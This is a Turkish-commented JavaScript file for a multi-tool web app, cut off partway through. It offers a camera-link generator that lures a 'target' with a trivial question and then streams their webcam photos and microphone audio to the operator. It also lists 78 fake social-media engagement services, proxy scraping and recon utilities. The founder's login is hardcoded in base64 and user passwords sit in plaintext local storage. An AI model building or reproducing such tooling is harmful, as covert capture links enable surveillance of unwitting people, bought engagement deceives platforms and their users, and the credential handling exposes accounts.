/* script.js — TAM DOSYA (v5.4 düzeltmeleri) */
const $ = id => document.getElementById(id);
const state = {
  user: null,
  pending: null,
  resendTimer: null,
  proxies: [],
  smm: { category: '1', selected: null },
  game: {
    mode: 'ai',
    board: Array(9).fill(''),
    turn: 'X',
    myMark: 'X',
    active: false,
    room: null,
    topic: null,
    opponent: null,
    difficulty: 'hard',
    searching: false,
    searchTimer: null,
    isHost: false
  },
  mqtt: null,
  friends: [],
  requests: [],
  currentService: null,
  cam: { session: null, photoCount: 0, audioCount: 0 }
};

const FOUNDER = {
  email: atob('Y2NjcnV6Z2FyZXJiYXNAZ21haWwuY29t'),
  password: atob('cnV6Z2FyMTQ='),
  username: '8cu9',
  role: 'Yetkili Kurucu'
};

/* ============================================================
   YARDIMCILAR
   ============================================================ */
function esc(s){ return String(s).replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c])); }
function fetchTimeout(url, options = {}, timeout = 10000){
  const ctrl = new AbortController();
  const t = setTimeout(() => ctrl.abort(), timeout);
  return fetch(url, { ...options, signal: ctrl.signal }).finally(() => clearTimeout(t));
}
function makeCode(username){
  const clean = (username || 'user').toLowerCase().replace(/[^a-z0-9]/g, '').slice(0, 8) || 'user';
  let h = 5381;
  const s = username || 'user';
  for (let i = 0; i < s.length; i++) h = ((h << 5) + h) + s.charCodeAt(i);
  return clean + '#' + (Math.abs(h) % 9000 + 1000);
}
function safeTopicCode(code){ return String(code || '').replace(/[^a-zA-Z0-9_]/g, '_'); }
function toast(msg){
  let el = document.createElement('div');
  el.textContent = msg;
  el.style.cssText = 'position:fixed;left:50%;bottom:24px;transform:translateX(-50%);background:#0a0a0a;color:#fff;border:1px solid #E30A17;padding:10px 16px;border-radius:10px;z-index:9999;font-weight:600;font-size:13px;max-width:90%;text-align:center;box-shadow:0 8px 24px rgba(0,0,0,.8)';
  document.body.appendChild(el);
  setTimeout(() => el.remove(), 2600);
}

/* ============================================================
   DB KATMANLARI
   ============================================================ */
const DB = {
  getUsers(){ try { return JSON.parse(localStorage.getItem('hst_users') || '{}'); } catch { return {}; } },
  saveUsers(u){ localStorage.setItem('hst_users', JSON.stringify(u)); },
  getSession(){ try { return JSON.parse(localStorage.getItem('hst_session') || 'null'); } catch { return null; } },
  setSession(s){ localStorage.setItem('hst_session', JSON.stringify(s)); },
  clearSession(){ localStorage.removeItem('hst_session'); },
  getProxies(){ try { return JSON.parse(localStorage.getItem('hst_proxies') || '[]'); } catch { return []; } },
  setProxies(p){ localStorage.setItem('hst_proxies', JSON.stringify(p)); },
  getSocial(email){ try { return JSON.parse(localStorage.getItem('hst_social') || '{}')[email] || { friends: [], requests: [] }; } catch { return { friends: [], requests: [] }; } },
  saveSocial(email, data){ try { const all = JSON.parse(localStorage.getItem('hst_social') || '{}'); all[email] = data; localStorage.setItem('hst_social', JSON.stringify(all)); } catch {} }
};

const HistoryDB = {
  get(){ try { return JSON.parse(localStorage.getItem('hst_history') || '[]'); } catch { return []; } },
  set(arr){ localStorage.setItem('hst_history', JSON.stringify(arr)); },
  add(entry){ const a = this.get(); a.unshift({ ...entry, ts: Date.now() }); this.set(a.slice(0, 500)); },
  clear(){ localStorage.removeItem('hst_history'); }
};

const LastUsersDB = {
  get(){ try { return JSON.parse(localStorage.getItem('hst_last_users') || '[]'); } catch { return []; } },
  add(u){ const a = this.get().filter(x => x.email !== u.email); a.unshift({ email: u.email, username: u.username, ts: Date.now() }); localStorage.setItem('hst_last_users', JSON.stringify(a.slice(0, 100))); }
};

/* ============================================================
   CAM SESSION ENCODE / DECODE — PADDING DÜZELTİLDİ
   ============================================================ */
function encodeCamSession(id){
  const b64 = btoa('hst:' + id);
  return b64.replace(/=+$/g, ''); // padding'i at
}
function decodeCamSession(enc){
  try {
    // base64 uzunluğunu 4'ün katına tamamla
    let s = enc.replace(/-/g, '+').replace(/_/g, '/');
    while (s.length % 4) s += '=';
    return atob(s).replace(/^hst:/, '');
  } catch { return null; }
}

/* ============================================================
   MÜZİK DB
   ============================================================ */
const MusicDB = {
  open(){
    return new Promise((res, rej) => {
      const req = indexedDB.open('hst_music_db', 1);
      req.onupgradeneeded = e => { e.target.result.createObjectStore('files'); };
      req.onsuccess = () => res(req.result);
      req.onerror = () => rej(req.error);
    });
  },
  async save(blob, name){
    const db = await this.open();
    return new Promise((res, rej) => {
      const tx = db.transaction('files', 'readwrite');
      tx.objectStore('files').put({ blob, name }, 'track');
      tx.oncomplete = res;
      tx.onerror = () => rej(tx.error);
    });
  },
  async load(){
    const db = await this.open();
    return new Promise((res, rej) => {
      const tx = db.transaction('files', 'readonly');
      const req = tx.objectStore('files').get('track');
      req.onsuccess = () => res(req.result || null);
      req.onerror = () => rej(req.error);
    });
  }
};

/* ============================================================
   SMM SERVİSLERİ (orijinal tablo — değişmedi)
   ============================================================ */
const SMM_SERVICES = {
  "1": { name: "Instagram Reels Yorum", id: "867dc0f4-b88f-4769-84b3-86d4f2413222", example: "https://www.instagram.com/reel/ABC123/" },
  "2": { name: "Instagram Reels İzlenme", id: "4b84456f-5d37-4d49-a534-99820e240438", example: "https://www.instagram.com/reel/ABC123/" },
  "3": { name: "Instagram Post Görüntülenme", id: "89128986-0d3c-4ce2-9b88-4d9906e5a415", example: "https://www.instagram.com/p/ABC123/" },
  "4": { name: "Instagram Ücretsiz Takipçi", id: "442bf6e5-b7df-4b7f-a056-0ac00926283c", example: "https://www.instagram.com/kullaniciadi/" },
  "5": { name: "Instagram Beğeni", id: "54739418-596a-4f59-8298-40c72863eb70", example: "https://www.instagram.com/reel/ABC123/" },
  "6": { name: "Instagram Repost", id: "efa3f5c2-163e-4201-817a-2abec14fce27", example: "https://www.instagram.com/reel/ABC123/" },
  "7": { name: "Instagram Yorum", id: "b860e8f2-5c3b-436b-829b-e09e88f26e13", example: "https://www.instagram.com/reel/ABC123/" },
  "8": { name: "Instagram Yoruma Beğeni", id: "e0856fb1-ffd3-45b6-a22f-3460c048e672", example: "https://www.instagram.com/reel/ABC123/" },
  "9": { name: "YouTube Abone", id: "90c02831-e8d6-4979-8c40-d92db7f46c63", example: "https://www.youtube.com/@kanaladi" },
  "10": { name: "YouTube İzlenme", id: "2282572a-ee29-4005-a79b-d9344f57e0f7", example: "https://youtu.be/VIDEO_ID" },
  "11": { name: "YouTube Yorum", id: "f86eabd4-02d6-49ac-8e2d-b3c68754f36c", example: "https://youtu.be/VIDEO_ID" },
  "12": { name: "Telegram Kanal Üyesi", id: "d7178d35-ed70-4ea2-bdea-1f8abf615d98", example: "https://t.me/kanaladi" },
  "13": { name: "Telegram Emoji Atma", id: "5fad7b88-76a6-406b-adf7-0a5b78886a66", example: "https://t.me/kanaladi/22" },
  "14": { name: "Telegram Görüntülenme", id: "5b41fdac-6e36-47ed-8b26-dce493ec3755", example: "https://t.me/kanaladi/22" },
  "15": { name: "TikTok Beğeni", id: "203c69ab-34b5-443c-93ee-445f429ac48b", example: "https://vt.tiktok.com/ABC123/" },
  "16": { name: "TikTok Yorum", id: "4e813f91-96b0-4efd-890a-313f359c202e", example: "https://vt.tiktok.com/ABC123/" },
  "17": { name: "TikTok İzlenme", id: "f490929f-99e1-47b9-a434-c9f4abed3ccc", example: "https://vt.tiktok.com/ABC123/" },
  "18": { name: "TikTok Takipçi", id: "1a49c42c-985c-4305-8783-a4651a83e658", example: "https://www.tiktok.com/@kullaniciadi" },
  "19": { name: "Instagram Anket Oyu", id: "a1b2c3d4-e5f6-7890-abcd-ef1234567890", example: "https://www.instagram.com/stories/kullaniciadi/123456789/" },
  "20": { name: "Instagram Etkileşim Gösterim", id: "b2c3d4e5-f6a7-8901-bcde-f23456789012", example: "https://www.instagram.com/p/ABC123/" },
  "21": { name: "Instagram Canlı Yayın İzlenme", id: "c3d4e5f6-a7b8-9012-cdef-345678901234", example: "https://www.instagram.com/kullaniciadi/live/" },
  "22": { name: "Instagram Hikaye Anket Oylama", id: "d4e5f6a7-b8c9-0123-defg-456789012345", example: "https://www.instagram.com/stories/kullaniciadi/123456789/" },
  "23": { name: "Instagram Hikaye Beğeni", id: "e5f6a7b8-c9d0-1234-efgh-567890123456", example: "https://www.instagram.com/stories/kullaniciadi/123456789/" },
  "24": { name: "Instagram Hikaye Yorum", id: "f6a7b8c9-d0e1-2345-fghi-678901234567", example: "https://www.instagram.com/stories/kullaniciadi/123456789/" },
  "25": { name: "Instagram Profil Ziyareti", id: "a7b8c9d0-e1f2-3456-ghij-789012345678", example: "https://www.instagram.com/kullaniciadi/" },
  "26": { name: "TikTok Canlı Yayın Beğeni", id: "b8c9d0e1-f2a3-4567-hijk-890123456789", example: "https://www.tiktok.com/@kullaniciadi/live" },
  "27": { name: "TikTok Canlı Yayın İzlenme", id: "c9d0e1f2-a3b4-5678-ijkl-901234567890", example: "https://www.tiktok.com/@kullaniciadi/live" },
  "28": { name: "TikTok Hikaye Beğeni", id: "d0e1f2a3-b4c5-6789-jklm-012345678901", example: "https://www.tiktok.com/story/123456789" },
  "29": { name: "TikTok Hikaye İzlenme", id: "e1f2a3b4-c5d6-7890-klmn-123456789012", example: "https://www.tiktok.com/story/123456789" },
  "30": { name: "TikTok Kaydetme", id: "f2a3b4c5-d6e7-8901-lmno-234567890123", example: "https://vt.tiktok.com/ABC123/" },
  "31": { name: "TikTok Yoruma Beğeni", id: "a3b4c5d6-e7f8-9012-mnop-345678901234", example: "https://vt.tiktok.com/ABC123/" },
  "32": { name: "YouTube Beğeni", id: "b4c5d6e7-f8a9-0123-nopq-456789012345", example: "https://youtu.be/VIDEO_ID" },
  "33": { name: "YouTube Canlı Yayın İzlenme", id: "c5d6e7f8-a9b0-1234-opqr-567890123456", example: "https://youtu.be/VIDEO_ID" },
  "34": { name: "YouTube Shorts İzlenme", id: "d6e7f8a9-b0c1-2345-pqrs-678901234567", example: "https://youtube.com/shorts/ABC123" },
  "35": { name: "Twitter Beğeni", id: "e7f8a9b0-c1d2-3456-qrst-789012345678", example: "https://twitter.com/kullaniciadi/status/123456789" },
  "36": { name: "Twitter Etkileşim", id: "f8a9b0c1-d2e3-4567-rstu-890123456789", example: "https://twitter.com/kullaniciadi/status/123456789" },
  "37": { name: "Twitter Hashtag Tıklaması", id: "a9b0c1d2-e3f4-5678-stuv-901234567890", example: "https://twitter.com/hashtag/etiket" },
  "38": { name: "Twitter Kaydetme", id: "b0c1d2e3-f4a5-6789-tuvw-012345678901", example: "https://twitter.com/kullaniciadi/status/123456789" },
  "39": { name: "Twitter Link Tıklaması", id: "c1d2e3f4-a5b6-7890-uvwx-123456789012", example: "https://twitter.com/kullaniciadi/status/123456789" },
  "40": { name: "Facebook Beğeni", id: "d2e3f4a5-b6c7-8901-vwxy-234567890123", example: "https://www.facebook.com/kullaniciadi/posts/123456789" },
  "41": { name: "Facebook Canlı Yayın İzlenme", id: "e3f4a5b6-c7d8-9012-wxyz-345678901234", example: "https://www.facebook.com/kullaniciadi/videos/123456789" },
  "42": { name: "Facebook Gönderi Paylaşım", id: "f4a5b6c7-d8e9-0123-xyza-456789012345", example: "https://www.facebook.com/kullaniciadi/posts/123456789" },
  "43": { name: "Facebook Grup Üyesi", id: "a5b6c7d8-e9f0-1234-yzab-567890123456", example: "https://www.facebook.com/groups/123456789" },
  "44": { name: "Facebook Hikaye İzlenme", id: "b6c7d8e9-f0a1-2345-zabc-678901234567", example: "https://www.facebook.com/stories/123456789" },
  "45": { name: "Facebook Sayfa Beğenisi", id: "c7d8e9f0-a1b2-3456-abcd-789012345678", example: "https://www.facebook.com/sayfaadi" },
  "46": { name: "LinkedIn Ücretsiz Araçlar", id: "d8e9f0a1-b2c3-4567-bcde-890123456789", example: "https://www.linkedin.com/in/kullaniciadi" },
  "47": { name: "Twitch Canlı Yayın İzlenme", id: "e9f0a1b2-c3d4-5678-cdef-901234567890", example: "https://www.twitch.tv/yayinci" },
  "48": { name: "Twitch İzlenme", id: "f0a1b2c3-d4e5-6789-defg-012345678901", example: "https://www.twitch.tv/videos/123456789" },
  "49": { name: "Twitch Takipçi", id: "a1b2c3d4-e5f6-7890-efgh-123456789012", example: "https://www.twitch.tv/yayinci" },
  "50": { name: "Snapchat Takipçi", id: "b2c3d4e5-f6a7-8901-fghi-234567890123", example: "https://www.snapchat.com/add/kullaniciadi" },
  "51": { name: "Snapchat İzlenme", id: "c3d4e5f6-a7b8-9012-ghij-345678901234", example: "https://www.snapchat.com/stories/123456789" },
  "52": { name: "SoundCloud Yorum", id: "d4e5f6a7-b8c9-0123-hijk-456789012345", example: "https://soundcloud.com/kullaniciadi/parca-adi" },
  "53": { name: "SoundCloud Takipçi", id: "e5f6a7b8-c9d0-1234-ijkl-567890123456", example: "https://soundcloud.com/kullaniciadi" },
  "54": { name: "SoundCloud Beğeni", id: "f6a7b8c9-d0e1-2345-jklm-678901234567", example: "https://soundcloud.com/kullaniciadi/parca-adi" },
  "55": { name: "SoundCloud Dinlenme", id: "a7b8c9d0-e1f2-3456-klmn-789012345678", example: "https://soundcloud.com/kullaniciadi/parca-adi" },
  "56": { name: "SoundCloud Reposts", id: "b8c9d0e1-f2a3-4567-lmno-890123456789", example: "https://soundcloud.com/kullaniciadi/parca-adi" },
  "57": { name: "Telegram Anket Oylama", id: "c9d0e1f2-a3b4-5678-mnop-901234567890", example: "https://t.me/kanaladi/22" },
  "58": { name: "Telegram Gönderi Görüntülenme", id: "d0e1f2a3-b4c5-6789-nopq-012345678901", example: "https://t.me/kanaladi/22" },
  "59": { name: "Telegram Grup Üyesi", id: "e1f2a3b4-c5d6-7890-opqr-123456789012", example: "https://t.me/kanaladi" },
  "60": { name: "Telegram Hikaye İzlenme", id: "f2a3b4c5-d6e7-8901-pqrs-234567890123", example: "https://t.me/kanaladi/22" },
  "61": { name: "Telegram Hikaye Reaksiyon", id: "a3b4c5d6-e7f8-9012-qrst-345678901234", example: "https://t.me/kanaladi/22" },
  "62": { name: "Telegram Otomatik Görüntülenme", id: "b4c5d6e7-f8a9-0123-rstu-456789012345", example: "https://t.me/kanaladi/22" },
  "63": { name: "Telegram Otomatik Reaksiyon", id: "c5d6e7f8-a9b0-1234-stuv-567890123456", example: "https://t.me/kanaladi/22" },
  "64": { name: "Telegram Reaksiyon", id: "d6e7f8a9-b0c1-2345-tuvw-678901234567", example: "https://t.me/kanaladi/22" },
  "65": { name: "Spotify Albüm Dinlenme", id: "e7f8a9b0-c1d2-3456-uvwx-789012345678", example: "https://open.spotify.com/album/123456789" },
  "66": { name: "Spotify Algoritmik Dinlenme", id: "f8a9b0c1-d2e3-4567-vwxy-890123456789", example: "https://open.spotify.com/track/123456789" },
  "67": { name: "Spotify Aylık Dinleyici", id: "a9b0c1d2-e3f4-5678-wxyz-901234567890", example: "https://open.spotify.com/artist/123456789" },
  "68": { name: "Spotify Çalma Listesi Kaydetme", id: "b0c1d2e3-f4a5-6789-xyza-012345678901", example: "https://open.spotify.com/playlist/123456789" },
  "69": { name: "Spotify Çalma Listesi Takipçi", id: "c1d2e3f4-a5b6-7890-yzab-123456789012", example: "https://open.spotify.com/playlist/123456789" },
  "70": { name: "Spotify Chart Dinlenme", id: "d2e3f4a5-b6c7-8901-zabc-234567890123", example: "https://open.spotify.com/track/123456789" },
  "71": { name: "Spotify Dinlenme", id: "e3f4a5b6-c7d8-9012-abcd-345678901234", example: "https://open.spotify.com/track/123456789" },
  "72": { name: "Spotify Kaydetme", id: "f4a5b6c7-d8e9-0123-bcde-456789012345", example: "https://open.spotify.com/track/123456789" },
  "73": { name: "Spotify Liste Dinlenme", id: "a5b6c7d8-e9f0-1234-cdef-567890123456", example: "https://open.spotify.com/playlist/123456789" },
  "74": { name: "Spotify Mobil Dinlenme", id: "b6c7d8e9-f0a1-2345-defg-678901234567", example: "https://open.spotify.com/track/123456789" },
  "75": { name: "Spotify Playlist Dinlenme", id: "c7d8e9f0-a1b2-3456-efgh-789012345678", example: "https://open.spotify.com/playlist/123456789" },
  "76": { name: "Spotify Podcast Dinlenme", id: "d8e9f0a1-b2c3-4567-fghi-890123456789", example: "https://open.spotify.com/episode/123456789" },
  "77": { name: "Spotify Podcast Takipçi", id: "e9f0a1b2-c3d4-5678-ghij-901234567890", example: "https://open.spotify.com/show/123456789" },
  "78": { name: "Spotify Takipçi", id: "f0a1b2c3-d4e5-6789-hijk-012345678901", example: "https://open.spotify.com/artist/123456789" }
};

const SMM_CATEGORIES = {
  "1": { ad: "Instagram", keys: ["1","2","3","4","5","6","7","8","19","20","21","22","23","24","25"] },
  "2": { ad: "YouTube", keys: ["9","10","11","32","33","34"] },
  "3": { ad: "Twitter / X", keys: ["35","36","37","38","39"] },
  "4": { ad: "Facebook", keys: ["40","41","42","43","44","45"] },
  "5": { ad: "TikTok", keys: ["15","16","17","18","26","27","28","29","30","31"] },
  "6": { ad: "Telegram", keys: ["12","13","14","57","58","59","60","61","62","63","64"] },
  "7": { ad: "Spotify", keys: ["65","66","67","68","69","70","71","72","73","74","75","76","77","78"] },
  "8": { ad: "Twitch", keys: ["47","48","49"] },
  "9": { ad: "SoundCloud", keys: ["52","53","54","55","56"] },
  "10": { ad: "Snapchat", keys: ["50","51"] },
  "11": { ad: "LinkedIn", keys: ["46"] }
};

/* ============================================================
   DOM READY
   ============================================================ */
document.addEventListener('DOMContentLoaded', () => {
  if (location.hash && location.hash.startsWith('#c=')) {
    const enc = location.hash.slice(3);
    const session = decodeCamSession(enc);
    if (session) { startCaptureMode(session); return; }
  }
  if (location.hash && location.hash.startsWith('#cam=')) {
    startCaptureMode(location.hash.slice(5));
    return;
  }
  bindTabs();
  bindEyes();
  bindAuth();
  bindOtp();
  bindMenu();
  bindLogout();
  bindMusic();
  checkSession();
  initMQTT();
});

function bindTabs(){
  document.querySelectorAll('.tab-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
      document.querySelectorAll('.auth-form').forEach(f => f.classList.remove('active'));
      btn.classList.add('active');
      $(btn.dataset.tab + 'Form').classList.add('active');
    });
  });
}
function bindEyes(){
  document.querySelectorAll('.eye-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      const inp = $(btn.dataset.target);
      inp.type = inp.type === 'password' ? 'text' : 'password';
      btn.textContent = inp.type === 'password' ? '👁' : '🙈';
    });
  });
}
function updateStrength(){
  const pw = $('regPassword').value;
  let s = 0;
  if (pw.length >= 6) s++;
  if (pw.length >= 10) s++;
  if (/[a-z]/.test(pw) && /[A-Z]/.test(pw)) s++;
  if (/\d/.test(pw)) s++;
  if (/[^a-zA-Z0-9]/.test(pw)) s++;
  const fill = $('strengthFill'), text = $('strengthText');
  fill.style.width = (s / 5) * 100 + '%';
  const colors = ['#ef4444','#f97316','#eab308','#22c55e','#10b981'];
  const labels = ['Çok Zayıf','Zayıf','Orta','Güçlü','Çok Güçlü'];
  fill.style.background = s ? colors[s - 1] : '#666';
  text.textContent = 'Şifre gücü: ' + (s ? labels[s - 1] : '-');
}
function bindAuth(){
  $('loginForm').addEventListener('submit', handleLogin);
  $('registerForm').addEventListener('submit', handleRegister);
  $('regPassword').addEventListener('input', updateStrength);
  $('verifyBtn').addEventListener('click', handleVerify);
  $('cancelVerify').addEventListener('click', closeVerify);
  $('resendCodeBtn').addEventListener('click', resendCode);
  $('copyCodeBtn').addEventListener('click', () => {
    const code = $('demoCode').textContent;
    if (navigator.clipboard) navigator.clipboard.writeText(code).then(() => toast('Kod kopyalandı: ' + code));
  });
  $('fillCodeBtn').addEventListener('click', () => {
    const code = $('demoCode').textContent.trim();
    if (code.length !== 6) return;
    const inputs = document.querySelectorAll('#otpInputs input');
    inputs.forEach((inp, i) => { inp.value = code[i] || ''; });
  });
}
function handleLogin(e){
  e.preventDefault();
  const email = $('loginEmail').value.trim().toLowerCase();
  const pass = $('loginPassword').value;
  if (email === FOUNDER.email && pass === FOUNDER.password){
    state.user = { ...FOUNDER, email, friendCode: makeCode(FOUNDER.username) };
    DB.setSession(state.user);
    LastUsersDB.add(state.user);
    enterApp();
    return;
  }
  const users = DB.getUsers();
  if (users[email] && users[email].banned){
    alert('Bu hesap banlanmış!');
    return;
  }
  if (users[email] && users[email].password === pass && users[email].verified){
    state.user = {
      email,
      username: users[email].username,
      role: users[email].role || 'Üye',
      friendCode: makeCode(users[email].username)
    };
    DB.setSession(state.user);
    LastUsersDB.add(state.user);
    enterApp();
    return;
  }
  alert('E-posta veya şifre hatalı!');
}
function handleRegister(e){
  e.preventDefault();
  const email = $('regEmail').value.trim().toLowerCase();
  const username = $('regUsername').value.trim();
  const pass = $('regPassword').value;
  const confirm = $('regPasswordConfirm').value;
  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) return alert('Geçerli bir e-posta gir!');
  if (username.length < 3) return alert('Kullanıcı adı en az 3 karakter olmalı!');
  if (pass !== confirm) return alert('Şifreler eşleşmiyor!');
  if (pass.length < 6) return alert('Şifre en az 6 karakter olmalı!');
  if (email === FOUNDER.email) return alert('Bu e-posta kullanılamaz!');
  const users = DB.getUsers();
  if (users[email]) return alert('Bu e-posta zaten kayıtlı!');
  const code = String(Math.floor(100000 + Math.random() * 900000));
  state.pending = { email, username, password: pass, code };
  $('demoCode').textContent = code;
  document.querySelectorAll('#otpInputs input').forEach(i => i.value = '');
  $('verifyModal').classList.add('active');
  startResendCooldown();
  sendEmailCode(email, username, code);
}
async function sendEmailCode(email, username, code){
  const st = $('mailStatus');
  st.textContent = 'E-posta gönderimi deneniyor...';
  try {
    const res = await fetchTimeout('https://formsubmit.co/ajax/cccruzgarerbas@gmail.com', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Accept': 'application/json' },
      body: JSON.stringify({
        _subject: 'Hapsolmusum Tool Doğrulama Kodu: ' + code,
        Eposta: email,
        Kullanici: username,
        Kod: code,
        Mesaj: 'Doğrulama kodun: ' + code
      })
    }, 8000);
    if (res.ok) st.textContent = '✅ E-posta gönderildi. Aşağıdaki kod da geçerli.';
    else st.textContent = 'Kod hazır. Aşağıdaki kodu kullan.';
  } catch {
    st.textContent = 'Kod hazır. Aşağıdaki kodu kullan.';
  }
}
function startResendCooldown(){
  const btn = $('resendCodeBtn');
  let sec = 60;
  btn.disabled = true;
  btn.textContent = `Tekrar Gönder (${sec}s)`;
  clearInterval(state.resendTimer);
  state.resendTimer = setInterval(() => {
    sec--;
    btn.textContent = `Tekrar Gönder (${sec}s)`;
    if (sec <= 0){
      clearInterval(state.resendTimer);
      btn.disabled = false;
      btn.textContent = 'Kodu Tekrar Gönder';
    }
  }, 1000);
}
async function resendCode(){
  if (!state.pending) return;
  const code = String(Math.floor(100000 + Math.random() * 900000));
  state.pending.code = code;
  $('demoCode').textContent = code;
  startResendCooldown();
  await sendEmailCode(state.pending.email, state.pending.username, code);
}
function bindOtp(){
  const inputs = document.querySelectorAll('#otpInputs input');
  inputs.forEach((inp, idx) => {
    inp.addEventListener('input', () => {
      inp.value = inp.value.replace(/\D/g, '');
      if (inp.value && idx < inputs.length - 1) inputs[idx + 1].focus();
    });
    inp.addEventListener('keydown', e => {
      if (e.key === 'Backspace' && !inp.value && idx > 0) inputs[idx - 1].focus();
    });
  });
}
function handleVerify(){
  if (!state.pending) return;
  const entered = Array.from(document.querySelectorAll('#otpInputs input')).map(i => i.value).join('');
  if (entered !== state.pending.code) return alert('Kod hatalı!');
  const users = DB.getUsers();
  users[state.pending.email] = {
    username: state.pending.username,
    password: state.pending.password,
    role: 'Üye',
    verified: true,
    createdAt: Date.now()
  };
  DB.saveUsers(users);
  state.user = {
    email: state.pending.email,
    username: state.pending.username,
    role: 'Üye',
    friendCode: makeCode(state.pending.username)
  };
  DB.setSession(state.user);
  LastUsersDB.add(state.user);
  state.pending = null;
  closeVerify();
  enterApp();
}
function closeVerify(){
  $('verifyModal').classList.remove('active');
  clearInterval(state.resendTimer);
  state.pending = null;
}

function enterApp(){
  $('authScreen').classList.add('hidden');
  $('appScreen').classList.add('active');
  $('welcomeText').textContent = `Hoş Geldiniz, ${state.user.username}`;
  $('menuUser').textContent = state.user.username;
  $('menuRole').textContent = state.user.role;
  $('menuFriendCode').textContent = state.user.friendCode;
  const social = DB.getSocial(state.user.email);
  state.friends = social.friends || [];
  state.requests = social.requests || [];
  subscribePersonalTopic();
  loadSavedMusic();
}
function checkSession(){
  const s = DB.getSession();
  if (s){
    state.user = s;
    if (!s.friendCode) s.friendCode = makeCode(s.username);
    enterApp();
  }
}
function bindLogout(){
  $('logoutBtn').addEventListener('click', () => {
    DB.clearSession();
    location.reload();
  });
}

function bindMenu(){
  const menu = $('sideMenu'), backdrop = $('menuBackdrop');
  $('hamburger').addEventListener('click', () => {
    menu.classList.toggle('open');
    backdrop.classList.toggle('active');
  });
  backdrop.addEventListener('click', () => {
    menu.classList.remove('open');
    backdrop.classList.remove('active');
  });
  document.querySelectorAll('.menu-list li[data-service]').forEach(li => {
    li.addEventListener('click', () => {
      menu.classList.remove('open');
      backdrop.classList.remove('active');
      openService(li.dataset.service);
    });
  });
  $('copyFriendCode').addEventListener('click', () => {
    if (navigator.clipboard) navigator.clipboard.writeText(state.user.friendCode).then(() => toast('Arkadaş kodun kopyalandı!'));
  });
}

const SERVICES = {
  'smm': { title: '🚀 Hapsolmusum SMM', desc: '78 servis, 11 kategori. Kategori ve servis seç, linki gönder.', run: openSMM },
  'camlink': {
    title: '📸 Kamera URL Oluşturucu',
    desc: 'Link üret. Hedef açtığında önce 2+2 sorusu, sonra tarayıcı kamera + mikrofon izni ister; izin verirse 5 saniye boyunca fotoğraf ve ses kayıtları canlı olarak buraya akar, sonra kamera/mikrofon kapanır.',
    run: openCamLink
  },
  'games': { title: '🎮 Oyun Alanı (XOX Online)', desc: 'Bota karşı oyna, rakip bul veya oda koduyla arkadaşını davet et.', run: openGames },
  'friends': { title: '👥 Arkadaşlar & Davet', desc: 'Arkadaş kodu ile ekle, XOX oyununa davet gönder.', run: openFriends },
  'history': { title: '📜 Kayıtlı Mesajlar', desc: 'Bu cihazda kayıtlı işlemler. Sadece bu tarayıcıda, başka kullanıcıya gitmez.', run: openHistory },
  'admin': { title: '🛡 Kurucu Panel', desc: 'Kullanıcı listesi, ban, son kullanan. Sadece kurucu için.', run: openAdmin },
  'proxy-fetch': { title: '🌐 Proxy Çek', desc: 'GitHub kaynaklarından HTTP/SOCKS proxy çeker.', run: svcProxyFetch },
  'proxy-check': { title: '✓ Proxy Listesi / Kontrol', desc: 'Kaydedilen proxy listesini görüntüle, filtrele ve indir.', run: svcProxyList },
  'username': { title: '👤 Username Check', desc: '60+ platformda kullanıcı adı arar.', input: true, placeholder: 'kullaniciadi', run: svcUsername },
  'dns': { title: '🔍 DNS + WHOIS', desc: 'Domain DNS kayıtları ve WHOIS/RDAP bilgisi.', input: true, placeholder: 'ornek.com', run: svcDNS },
  'geoip': { title: '📍 IP Geolocation', desc: 'IP lokasyon, ISP, ASN ve harita linki.', input: true, placeholder: '8.8.8.8', run: svcGeoIP },
  'subdomain': { title: '🌳 Subdomain Enum', desc: 'Alt alan adlarını tarar (DoH).', input: true, placeholder: 'ornek.com', run: svcSubdomain },
  'portscan': { title: '🔌 Port Scanner', desc: 'HTTP/HTTPS port erişilebilirlik kontrolü.', input: true, placeholder: 'ornek.com', run: svcPortScan },
  'breach': { title: '📧 Email Breach', desc: 'HaveIBeenPwned breach kontrolü (opsiyonel API key).', input: true, placeholder: 'eposta@ornek.com', run: svcBreach },
  'ssl': { title: '🔒 SSL Certificate', desc: 'crt.sh üzerinden SSL sertifikaları.', input: true, placeholder: 'ornek.com', run: svcSSL },
  'wayback': { title: '📚 Wayback Machine', desc: 'Arşiv kayıtları.', input: true, placeholder: 'ornek.com', run: svcWayback },
  'url': { title: '🔗 URL Analyzer', desc: 'Sayfa başlığı, meta ve içerik analizi.', input: true, placeholder: 'https://ornek.com', run: svcURLAnalyze },
  'cve': { title: '⚠ CVE Search', desc: 'NVD CVE araması.', input: true, placeholder: 'apache', run: svcCVE },
  'security': { title: '🛡 Security Headers', desc: 'Güvenlik başlıkları ve HTML analizi.', input: true, placeholder: 'https://ornek.com', run: svcSecurity }
};

function openService(key){
  const svc = SERVICES[key];
  if (!svc){ toast('Servis bulunamadı: ' + key); return; }
  state.currentService = key;
  const panel = $('servicePanel');
  panel.innerHTML = `
    <div class="service-title">${svc.title}</div>
    <div class="service-desc">${svc.desc}</div>
    ${svc.input ? `
      <form class="service-form" id="svcForm">
        <input type="text" id="svcInput" placeholder="${esc(svc.placeholder)}" required autocomplete="off">
        <button type="submit" id="svcRun">SORGULA</button>
      </form>` : ''}
    <div class="service-output" id="svcOutput">> Hazır...</div>
  `;
  if (svc.input){
    $('svcForm').addEventListener('submit', async e => {
      e.preventDefault();
      const val = $('svcInput').value.trim();
      if (!val) return;
      const btn = $('svcRun');
      btn.disabled = true; btn.textContent = 'ÇALIŞIYOR...';
      $('svcOutput').innerHTML = '';
      try { await svc.run(val); }
      catch (err){ log('err', '✗ Hata: ' + err.message); }
      finally { btn.disabled = false; btn.textContent = 'SORGULA'; }
    });
  } else {
    $('svcOutput').innerHTML = '';
    svc.run();
  }
}

function log(cls, msg){
  const el = $('svcOutput');
  if (!el) return;
  const line = document.createElement('div');
  if (cls) line.className = cls;
  line.textContent = msg;
  el.appendChild(line);
  el.scrollTop = el.scrollHeight;
}

/* ============================================================
   SMM (orijinal — değişmedi)
   ============================================================ */
function buildFP(){
  const sw = window.screen?.width || 414;
  const sh = window.screen?.height || 896;
  const vw = window.innerWidth || 414;
  const vh = window.innerHeight || 896;
  const cores = navigator.hardwareConcurrency || 4;
  const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'Europe/Istanbul';
  const lang = navigator.language || 'tr-TR';
